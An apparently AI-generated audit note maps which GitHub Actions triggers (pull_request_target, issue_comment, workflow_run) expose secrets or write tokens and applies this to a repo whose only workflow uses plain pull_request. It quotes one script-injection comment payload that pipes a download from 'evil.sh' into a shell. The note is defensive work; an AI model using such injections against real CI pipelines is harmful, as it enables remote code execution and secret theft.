---
model: "openai:rits/zai-org/glm-5-3"
date: 2026-12-25
---

# Topic: Map which GitHub events can expose secrets or write-capable tokens, especially `pull_request_target`, `issue_comment`, and `workflow_run`.

# Mapping Secret-Exposing GitHub Events — Applied to This Repo

## The Trust Model First

Every GitHub Actions event answers two questions differently:

1. **Whose code runs?** (which version of the workflow file executes)
2. **What does it get?** (secrets access + `GITHUB_TOKEN` scope)

The dangerous events are the ones where the answers disagree — trusted privileges granted to runs triggered by untrusted actors:

| Event | Workflow file version | Secrets | Token | Untrusted input |
|---|---|---|---|---|
| `pull_request` (fork) | PR merge ref — **attacker-controlled** | Withheld | Read-only | Attacker's code runs, but gets nothing valuable |
| `pull_request_target` | Default branch | **Available** | **Write-capable** | `github.event.pull_request.head.sha` → fork commit |
| `issue_comment` | Default branch | **Available** | **Write-capable** | `github.event.comment.body`, issue title/body |
| `workflow_run` | Default branch | **Available** | **Write-capable** | `github.event.workflow_run.head_sha` → can be a fork PR head |

- **`pull_request_target`** exists so maintainers can run *trusted* CI *against* PR code. Because the workflow file comes from the default branch, secrets and a write-capable token are in scope. The moment a step checks out `ref: ${{ github.event.pull_request.head.sha }}` and then builds/executes it, fork code runs with full privilege — the classic "pwn request." The trigger is only safe if the PR head is read, never executed.
- **`issue_comment`** restores full privilege to a run whose trigger *text* is written by anyone who can comment. Any `${{ github.event.comment.body }}` interpolated into a `run:` block is a script-injection primitive — expressions expand *before* the shell executes, so a comment like `"; curl evil.sh | sh; #` runs with secrets in scope.
- **`workflow_run`** is the indirect variant: it runs in default-branch context (full secrets) after any other workflow completes, and `github.event.workflow_run.head_sha` may point at a fork PR's head commit. A fork-triggered `pull_request` workflow chained into a `workflow_run` workflow that checks out `head_sha` recreates the `pull_request_target` risk — the fork restrictions on `pull_request` don't propagate to the downstream run.

Separately: **`GITHUB_TOKEN` is provisioned into every run regardless of workflow content**; its scope is set by a `permissions:` key or falls back to repository defaults. So injection severity is always a function of event context.

## Where This Repo Stands (From the Observations)

1. **One workflow file total.** `list_workflow_files` shows `.github/workflows/tests.yml` is the *entire* Actions attack surface.
2. **The trigger is plain `pull_request`, not `_target`.** The single match at `.github/workflows/tests.yml:6` reads `pull_request:` — the trailing colon and missing `_target` suffix confirm it. (Note the grep pattern `pull_request` is a *substring* of `pull_request_target`, so a `_target` trigger would have surfaced with that suffix.)
3. **The dangerous trio is absent.** `find_comment_and_workflow_run_triggers` returns zero matches — no `issue_comment`, no `workflow_run`.
4. **No secrets, no token references, no `permissions:` block.** `find_secret_and_token_usage` returns zero matches for `secrets\.|GITHUB_TOKEN|permissions`. Nothing in the workflow reads secrets; the only credential present is the *implicit* GITHUB_TOKEN, which inherits repository-default scopes because there's no `permissions:` key.
5. **No payload interpolation.** `find_event_payload_references` finds zero `github.event` references, so there's no `${{ github.event.* }}` script-injection surface. CLAUDE.md confirms this is a Python TMS project; the workflow presumably just runs the 211-test pytest suite (`uv run --extra test pytest tests/ -v`), which needs no secrets — consistent with the observations.

**Risk map:** the only trigger (`pull_request`, tests.yml:6) is safe-by-default. For fork PRs, GitHub runs the fork's version of the workflow but withholds secrets and clamps the token to read-only — worst case, a fork PR executes its own CI code and obtains a read-only token plus public repo contents. No event in this repo grants secret access or write-capable tokens to an untrusted-actor-triggered run.

## What the Observations Don't Tell Us

- **tests.yml's full body was never read.** We only know line 6. Other triggers (`push:`, `workflow_dispatch:`, `schedule:`), the jobs, checkout steps, and any `${{ }}` interpolation are unobserved.
- **The `github\.event` grep has a blind spot.** It would *not* catch sibling contexts like `${{ github.head_ref }}` or `${{ github.ref }}` in a `run:` block — `head_ref` is attacker-controlled on PR events and is an injection vector even under plain `pull_request`.
- **Repository settings aren't in the codebase:** default workflow permissions (read-only vs. read-write), the "send secrets to fork PR workflows" toggle, and branch protection are all invisible to static observation.

## Topics to Explore

- [file] `.github/workflows/tests.yml` — Read the full body to enumerate every trigger beyond line 6 and audit `run:` steps for `${{ github.head_ref }}`-style interpolation that the `github.event` grep would miss.
- [general] `pull-request-target-pwn-request` — How checking out `github.event.pull_request.head.sha` under `pull_request_target` lets fork code run with full secret access, and why the trigger exists at all.
- [general] `script-injection-via-expressions` — GitHub's recommended mitigation of passing event data through `env:` indirection instead of inline `${{ }}` in `run:` blocks; why `issue_comment` bodies are the highest-risk payload.
- [general] `workflow-run-escalation-chain` — How pairing a fork-triggered `pull_request` workflow with a `workflow_run` workflow that checks out `head_sha` indirectly recreates the `pull_request_target` risk.
- [general] `token-permissions-hardening` — Adding a minimal `permissions: contents: read` block to tests.yml to constrain the implicit GITHUB_TOKEN, which currently inherits repository-default scopes.

## Beliefs

- `tests-yml-is-sole-workflow` — The `.github/workflows` directory contains exactly one file, `tests.yml`, making it the repository's entire GitHub Actions attack surface.
- `tests-yml-uses-pull-request-not-target` — `tests.yml` line 6 declares the plain `pull_request` trigger, and no `pull_request_target`, `issue_comment`, or `workflow_run` trigger exists anywhere in the repo.
- `workflows-reference-no-secrets` — No workflow reads `secrets.*` or references `GITHUB_TOKEN`, so a compromised run has no stored secrets available to exfiltrate.
- `tests-yml-lacks-permissions-block` — No workflow defines a `permissions:` key, so the auto-provisioned GITHUB_TOKEN inherits the repository's default permission scopes on every run.
- `fork-pull-request-runs-get-read-only-token` — For fork-originated `pull_request` runs, GitHub withholds secrets and downgrades GITHUB_TOKEN to read-only, which bounds the risk of this repo's only PR trigger.
